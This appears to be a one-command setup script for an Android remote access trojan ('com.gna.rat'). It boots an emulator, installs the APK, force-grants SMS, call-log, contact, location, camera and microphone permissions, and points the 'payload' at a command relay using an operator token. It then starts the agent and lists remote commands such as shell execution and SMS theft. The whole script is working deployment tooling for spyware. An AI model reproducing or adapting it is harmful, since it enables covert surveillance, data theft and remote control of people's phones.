#!/usr/bin/env bash
#
# One-command emulator setup: install the system image, create an AVD,
# boot it, install the APK, start the agent, and confirm the device
# registers with the relay.
#
#   ./demo_emulator.sh
#
# It reuses the toolchain installed by setup.sh, so run that first.
#
# Note: without KVM the emulator runs under TCG software emulation and
# takes 10-20 minutes to boot. On a machine with hardware acceleration it
# is far quicker. A physical handset over ADB is always the better demo.
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$HERE"

TOOLCHAIN_DIR="${TOOLCHAIN_DIR:-$HERE/toolchain}"
export ANDROID_HOME="$TOOLCHAIN_DIR/android-sdk"
export ANDROID_SDK_ROOT="$ANDROID_HOME"
export JAVA_HOME="$TOOLCHAIN_DIR/jdk"
export PATH="$JAVA_HOME/bin:$ANDROID_HOME/cmdline-tools/latest/bin:$ANDROID_HOME/platform-tools:$ANDROID_HOME/emulator:$PATH"

AVD_NAME=rat_demo
RELAY_PORT="${RELAY_PORT:-8443}"
CONSOLE_PORT="${CONSOLE_PORT:-8080}"
# The emulator reaches the host machine's loopback through 10.0.2.2.
RELAY_URL="http://10.0.2.2:${RELAY_PORT}"
TOKEN=$(python3 -c "import json;print(json.load(open('$HERE/relay/config.json'))['operator_token'])")

log() { echo; echo "==> $*"; }

for TOOL in sdkmanager avdmanager emulator adb; do
  command -v "$TOOL" >/dev/null 2>&1 || {
    echo "error: $TOOL not found. Run ./setup.sh first."; exit 1; }
done

log "Installing the system image"
# The package listing uses slashes; sdkmanager --install needs semicolons.
SDK_LIST=/tmp/sdk_packages.txt
sdkmanager --list > "$SDK_LIST" 2>/dev/null || true
# A COMPLETE image, not an ATD one. The ATD (Automated Test Device)
# images are stripped of system services, and on a software-emulated
# machine they stall before the package manager comes up - so the APK
# cannot be installed and the demo cannot run.
IMG=""
for CAND in "system-images/android-29/default/x86_64" \
            "system-images/android-30/default/x86_64" \
            "system-images/android-30/google_apis/x86_64" \
            "system-images/android-31/default/x86_64"; do
  if grep -q "$CAND" "$SDK_LIST"; then
    IMG=$(echo "$CAND" | tr '/' ';')
    break
  fi
done
if [ -z "$IMG" ]; then
  echo "error: no suitable x86_64 system image found"
  exit 1
fi
echo "    using $IMG"
sdkmanager --install "$IMG" 2>&1 | tail -2

log "Creating the AVD"
echo "no" | avdmanager delete avd -n "$AVD_NAME" 2>/dev/null || true
echo "no" | avdmanager create avd -n "$AVD_NAME" -k "$IMG" -d pixel_6 --force 2>&1 | tail -2

log "Starting the emulator"
pkill -f "emulator -avd $AVD_NAME" 2>/dev/null || true
sleep 2
# Without KVM the emulator needs an explicit opt-in for TCG software
# emulation; it refuses to start with "-accel off" otherwise.
export ANDROID_I_WANT_MY_TCG=yes
emulator -avd "$AVD_NAME" \
  -no-window -no-audio -no-boot-anim \
  -gpu swiftshader_indirect -no-snapshot \
  -accel off \
  -partition-size 2048 \
  -memory 2048 \
  > "$HERE/emulator.log" 2>&1 &
EMU_PID=$!
echo "    pid $EMU_PID"

adb start-server 2>/dev/null || true
echo "    waiting for boot (slow without KVM, 10-30 minutes)..."
# The reliable signal is the package manager answering, not
# sys.boot_completed: on some images that property is never set, and on
# a software-emulated machine the wait can outlast the property.
BOOTED=0
for i in $(seq 1 200); do
  if adb devices | grep -q "emulator-"; then
    OUT=$(adb shell 'pm list packages 2>&1 | head -1' 2>/dev/null | tr -d '\r')
    if echo "$OUT" | grep -q "package:"; then
      echo "    booted after ~$((i*15))s"
      BOOTED=1
      break
    fi
  fi
  sleep 15
done
if [ "$BOOTED" != "1" ]; then
  echo "error: the emulator did not boot in 50 minutes"
  tail -20 "$HERE/emulator.log"
  exit 1
fi
adb devices -l | tail -2

log "Installing the APK"
# The install must be CHECKED. adb can report a failure in its output and
# still exit 0, and every later step then fails for the wrong reason.
INSTALL_OUT=$(adb install -r "$HERE/android/app/build/outputs/apk/debug/app-debug.apk" 2>&1)
echo "    $INSTALL_OUT" | tail -2
if ! echo "$INSTALL_OUT" | grep -q "Success"; then
  echo "error: the APK did not install."
  echo "       $INSTALL_OUT" | tail -3
  echo
  echo "       The most common cause is that the emulator has not finished"
  echo "       booting: adb accepts connections before the package manager is"
  echo "       up, and then 'pm list packages' answers 'Can't find service:"
  echo "       package'. Wait for the boot to complete and run this again."
  exit 1
fi

# Confirm the package really is there before going further.
if ! adb shell pm list packages 2>&1 | grep -q "com.gna.rat"; then
  echo "error: com.gna.rat is not in the package list after installing."
  exit 1
fi

log "Granting the runtime permissions"
GRANT_FAIL=0
for P in READ_SMS READ_CALL_LOG READ_CONTACTS ACCESS_FINE_LOCATION \
         ACCESS_COARSE_LOCATION CAMERA RECORD_AUDIO POST_NOTIFICATIONS; do
  OUT=$(adb shell pm grant com.gna.rat "android.permission.$P" 2>&1 | tr -d '\r')
  if echo "$OUT" | grep -qiE "error|exception|not found|denied"; then
    echo "    $P: NOT GRANTED ($OUT)"
    GRANT_FAIL=$((GRANT_FAIL+1))
  else
    echo "    $P: granted"
  fi
done
if [ "$GRANT_FAIL" -gt 0 ]; then
  echo
  echo "error: $GRANT_FAIL permission(s) could not be granted."
  echo "       Some are refused on Android 11+ unless the app is the default"
  echo "       SMS or phone app; the agent still works without them."
fi

log "Pointing the payload at the relay"
adb shell "run-as com.gna.rat mkdir -p /data/data/com.gna.rat/shared_prefs" 2>/dev/null || true
cat > /tmp/rat_config.xml <<EOF
<?xml version='1.0' encoding='utf-8' standalone='yes' ?>
<map>
    <string name="relay_url">$RELAY_URL</string>
    <string name="operator_token">$TOKEN</string>
    <int name="poll_min_seconds" value="5" />
    <int name="poll_max_seconds" value="60" />
    <boolean name="registered" value="false" />
</map>
EOF
adb push /tmp/rat_config.xml /data/local/tmp/rat_config.xml > /dev/null 2>&1
adb shell "run-as com.gna.rat sh -c 'cp /data/local/tmp/rat_config.xml /data/data/com.gna.rat/shared_prefs/rat_config.xml'" 2>/dev/null

log "Starting the agent service"
adb shell am start-foreground-service -n com.gna.rat/.AgentService 2>&1 | tr -d '\r'
sleep 5
adb shell am startservice -n com.gna.rat/.AgentService 2>&1 | tr -d '\r'
sleep 10

log "The agent's log"
adb logcat -d -s RATAgent:* 2>/dev/null | tail -20

log "Is the device on the relay?"
curl -s -m 8 -H "X-Operator-Token: $TOKEN" "http://127.0.0.1:${RELAY_PORT}/op/devices" \
  | python3 -m json.tool 2>/dev/null | head -30

cat <<EOF

======================================================
  DEMO READY
======================================================

  Open the console at http://127.0.0.1:${CONSOLE_PORT}
  The emulated device should be listed as ONLINE.

  Try a command from the console, for example:
      shell      id
      device_info
      get_sms

  To stop the emulator:
      kill $EMU_PID

======================================================
EOF